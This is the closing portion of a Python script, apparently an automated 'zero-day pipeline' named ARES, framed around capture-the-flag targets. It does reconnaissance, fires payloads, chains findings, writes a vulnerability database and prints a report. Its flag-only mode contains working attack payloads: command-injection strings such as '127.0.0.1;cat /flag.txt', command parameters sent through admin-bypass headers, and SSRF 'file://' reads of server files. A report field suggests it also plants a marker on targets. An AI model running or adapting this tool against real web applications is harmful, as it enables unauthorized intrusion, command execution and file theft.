        'capture_log': capture.get('capture_log', []),
        'hidden_files': surface.hidden_files,
        'admin_bypasses': surface.admin_bypasses,
    }

    # Build confirmed vuln entries
    for i, finding in enumerate(confirmed, 1):
        entry = {
            'id': f'ARES-{ts}-{i:04d}',
            'vuln_type': finding.get('vuln_class', finding.get('vuln_type', 'unknown')),
            'endpoint': finding['path'],
            'param': finding['param'],
            'original_payload': finding.get('payload', '')[:200],
            'confirmation_payload': finding.get('confirmation_payload', ''),
            'confirmation_marker': finding.get('confirmation_marker', ''),
            'confirmed': finding.get('confirmed', False),
            'rce': finding.get('rce', False),
            'severity': 'critical' if finding.get('rce') else 'high',
            'chain_steps': finding.get('chain_count', 0),
            'chains': finding.get('chains', []),
        }
        report['confirmed_vulnerabilities'].append(entry)

    with open(report_file, 'w') as f:
        json.dump(report, f, indent=2, default=str)

    # Update the zero-day confirmed DB
    _update_zero_day_db(confirmed, target)

    print(f'  Report: {report_file}')
    print(f'  DB:     {ZERO_DAY_DB}')

    # Print summary
    print(f'\n{"="*70}')
    print(f'  ARES ZERO-DAY PIPELINE — FINAL REPORT')
    print(f'{"="*70}')
    print(f'  Target:     {target}')
    print(f'  Time:       {total_time:.1f}s')
    print(f'  Endpoints:  {report["summary"]["endpoints_discovered"]}')
    print(f'  Confirmed:  {report["summary"]["confirmed_vulns"]} vulnerabilities')
    print(f'  RCE:        {report["summary"]["rce_confirmed"]}')
    print(f'  Flags:      {report["summary"]["flags_captured"]}')
    print(f'  CURRAHEE:   {"YES" if report["summary"]["currahee_planted"] else "NO"}')

    if capture.get('flags'):
        print(f'\n  FLAGS CAPTURED:')
        for flag in capture['flags']:
            print(f'    {flag}')

    if confirmed:
        print(f'\n  CONFIRMED VULNERABILITIES:')
        for entry in report['confirmed_vulnerabilities']:
            rce_tag = ' [RCE]' if entry['rce'] else ''
            print(f'    {entry["id"]} [{entry["vuln_type"]}]{rce_tag} '
                  f'{entry["endpoint"]}?{entry["param"]}')

    print(f'{"="*70}')

    return report_file


def _update_zero_day_db(confirmed: list[dict], target: str):
    """Append confirmed findings to the zero-day database."""
    ZERO_DAY_DB.parent.mkdir(parents=True, exist_ok=True)

    # Load existing
    existing = []
    if ZERO_DAY_DB.exists():
        try:
            with open(ZERO_DAY_DB) as f:
                existing = json.load(f)
        except (json.JSONDecodeError, IOError):
            existing = []

    # Get next ID
    max_id = 0
    for entry in existing:
        eid = entry.get('id', '')
        if eid.startswith('ARES-'):
            try:
                num = int(eid.split('-')[1])
                if num > max_id:
                    max_id = num
            except (IndexError, ValueError):
                pass

    # Deduplicate: don't add if same (target_type, endpoint, param, vuln_type) exists
    existing_keys = set()
    for entry in existing:
        key = (entry.get('endpoint', ''), entry.get('param', ''), entry.get('vuln_type', ''))
        existing_keys.add(key)

    for finding in confirmed:
        key = (finding['path'], finding['param'], finding.get('vuln_class', ''))
        if key in existing_keys:
            continue

        max_id += 1
        new_entry = {
            'id': f'ARES-{max_id:04d}',
            'discovered': datetime.now(timezone.utc).isoformat(),
            'target': target,
            'target_type': 'web',
            'vuln_type': finding.get('vuln_class', finding.get('vuln_type', 'unknown')),
            'endpoint': finding['path'],
            'param': finding['param'],
            'payload': finding.get('confirmation_payload', finding.get('payload', '')),
            'bypass_technique': finding.get('confirmation_marker', ''),
            'confirmation': finding.get('confirmation_marker', ''),
            'severity': 'critical' if finding.get('rce') else 'high',
            'rce': finding.get('rce', False),
            'chain': [c.get('step', '') for c in finding.get('chains', [])],
            'flag_captured': False,  # Updated later
            'notes': f'Discovered by ARES pipeline on {target}',
        }
        existing.append(new_entry)
        existing_keys.add(key)

    with open(ZERO_DAY_DB, 'w') as f:
        json.dump(existing, f, indent=2)


# ═══════════════════════════════════════════════════════════════
#  FLAG-ONLY MODE — Fast flag capture without full testing
# ═══════════════════════════════════════════════════════════════

def flag_only_mode(target: str, timeout: int = 5):
    """Quick flag capture: recon + direct access + known vectors."""
    print(f'\n{"="*70}')
    print(f'  ARES FLAG-ONLY MODE — Fast flag capture on {target}')
    print(f'{"="*70}')
    start = time.time()

    flags = []

    # 1. Direct flag file access
    print('  [1] Direct flag file access...')
    for flag_path in FLAG_PATHS:
        status, body, _ = _get(f'{target}{flag_path}', timeout=timeout)
        if status == 200 and body.strip():
            import re
            for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                if m.group(0) not in flags:
                    flags.append(m.group(0))
                    print(f'    FLAG: {m.group(0)}')
            if not flags and len(body.strip()) < 200:
                content = body.strip()
                flags.append(content)
                print(f'    CONTENT: {content[:80]}')

    # 2. Pathfinder recon
    print('  [2] Pathfinder recon...')
    surface = scan(target, timeout=timeout)
    for f in surface.flags:
        if f not in flags:
            flags.append(f)
            print(f'    FLAG from recon: {f}')

    # 3. Quick CMDi on common endpoints
    print('  [3] Quick CMDi checks...')
    cmdi_attempts = [
        ('/ping.php', 'host', '127.0.0.1%0acat /flag.txt'),
        ('/ping.php', 'host', '127.0.0.1%0acat /var/www/html/flag.txt'),
        ('/ping.php', 'host', '127.0.0.1;cat /flag.txt'),
        ('/diag', 'cmd', 'cat /flag.txt'),
        ('/exec', 'cmd', 'cat /flag.txt'),
        ('/debug', 'cmd', 'cat /flag.txt'),
    ]
    for path, param, payload in cmdi_attempts:
        status, body, _ = _fire_payload(target, path, param, payload, timeout)
        if body:
            import re
            for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                if m.group(0) not in flags:
                    flags.append(m.group(0))
                    print(f'    FLAG via CMDi: {m.group(0)}')

    # 4. Admin bypass + flag
    print('  [4] Admin bypass checks...')
    for bypass in surface.admin_bypasses:
        # Try cmd param on bypassed admin
        for cmd_param in ['cmd', 'command', 'action']:
            for cmd in ['cat /flag.txt', 'cat /var/www/html/flag.txt']:
                url = f'{target}{bypass["path"]}?{cmd_param}={urllib.parse.quote(cmd)}'
                status, body, _ = _get(url, headers=bypass['headers'], timeout=timeout)
                if body:
                    import re
                    for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                        if m.group(0) not in flags:
                            flags.append(m.group(0))
                            print(f'    FLAG via admin bypass: {m.group(0)}')

    # 5. SSRF flag read
    print('  [5] SSRF flag checks...')
    ssrf_eps = [ep for ep in surface.endpoints if ep.vuln_class == 'ssrf']
    for ep in ssrf_eps:
        for param in ep.all_params():
            for flag_path in ['/flag.txt', '/var/www/html/flag.txt']:
                status, body, _ = _fire_payload(target, ep.path, param,
                                                f'file://{flag_path}', timeout)
                if body:
                    import re
                    for m in re.finditer(r'(?:CTF|FLAG|flag|ctf)\{[^}]+\}', body):
                        if m.group(0) not in flags:
                            flags.append(m.group(0))
                            print(f'    FLAG via SSRF: {m.group(0)}')

    elapsed = time.time() - start
    print(f'\n  FLAG-ONLY complete: {len(flags)} flag(s) in {elapsed:.1f}s')
    if flags:
        for f in flags:
            print(f'    {f}')
    else:
        print('    No flags captured. Try full pipeline mode.')

    return flags


# ═══════════════════════════════════════════════════════════════
#  MAIN PIPELINE
# ═══════════════════════════════════════════════════════════════

def run_pipeline(target: str, max_payloads: int = 1000, workers: int = 30,
                 timeout: int = 5, flag_only: bool = False):
    """Run the full 6-phase zero-day pipeline."""

    print(f'\n{"#"*70}')
    print(f'  ARES ZERO-DAY PIPELINE')
    print(f'  Target: {target}')
    print(f'  Time:   {datetime.now(timezone.utc).isoformat()}')
    print(f'  Mode:   {"FLAG-ONLY" if flag_only else "FULL PIPELINE"}')
    print(f'{"#"*70}')

    if flag_only:
        flag_only_mode(target, timeout=timeout)
        return

    pipeline_start = time.time()

    # Phase 1: RECON
    surface, plan = phase_recon(target, timeout=timeout)

    # Phase 2: TARGETED FIRE
    hits = phase_targeted_fire(target, plan, max_payloads=max_payloads,
                               workers=workers, timeout=timeout)

    # Phase 3: VALIDATE
    confirmed = phase_validate(target, hits, workers=min(workers, 10),
                               timeout=timeout)

    # Phase 4: CHAIN
    confirmed = phase_chain(target, confirmed, timeout=timeout)

    # Phase 5: CAPTURE
    capture = phase_capture(target, confirmed, surface, timeout=timeout)

    # Phase 6: REPORT
    total_time = time.time() - pipeline_start
    report_file = phase_report(target, surface, confirmed, capture, total_time)

    return report_file


# ═══════════════════════════════════════════════════════════════
#  CLI
# ═══════════════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(
        description='ARES Zero-Day Pipeline — Autonomous exploit discovery',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 scripts/zero_day_pipeline.py http://localhost:9090
  python3 scripts/zero_day_pipeline.py http://localhost:9090 --max-payloads 500
  python3 scripts/zero_day_pipeline.py http://localhost:9090 --flag-only
  python3 scripts/zero_day_pipeline.py http://localhost:9090 --workers 50
        """,
    )
    parser.add_argument('target', help='Target URL (e.g., http://localhost:9090)')
    parser.add_argument('--max-payloads', type=int, default=1000,
                        help='Max payloads per endpoint (default: 1000)')
    parser.add_argument('--workers', type=int, default=30,
                        help='Concurrent workers (default: 30)')
    parser.add_argument('--timeout', type=int, default=5,
                        help='Request timeout in seconds (default: 5)')
    parser.add_argument('--flag-only', action='store_true',
                        help='Skip full test, just capture the flag fast')
    args = parser.parse_args()

    target = args.target.rstrip('/')
    run_pipeline(target, max_payloads=args.max_payloads, workers=args.workers,
                 timeout=args.timeout, flag_only=args.flag_only)


if __name__ == '__main__':
    main()
